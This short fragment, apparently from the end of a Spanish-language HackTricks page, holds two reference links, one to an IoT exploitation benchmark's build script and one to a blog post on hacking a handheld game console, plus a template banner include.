- [19] [Script selector de compilación de IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Hackear la consola portátil My Arcade Contra - Parte II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
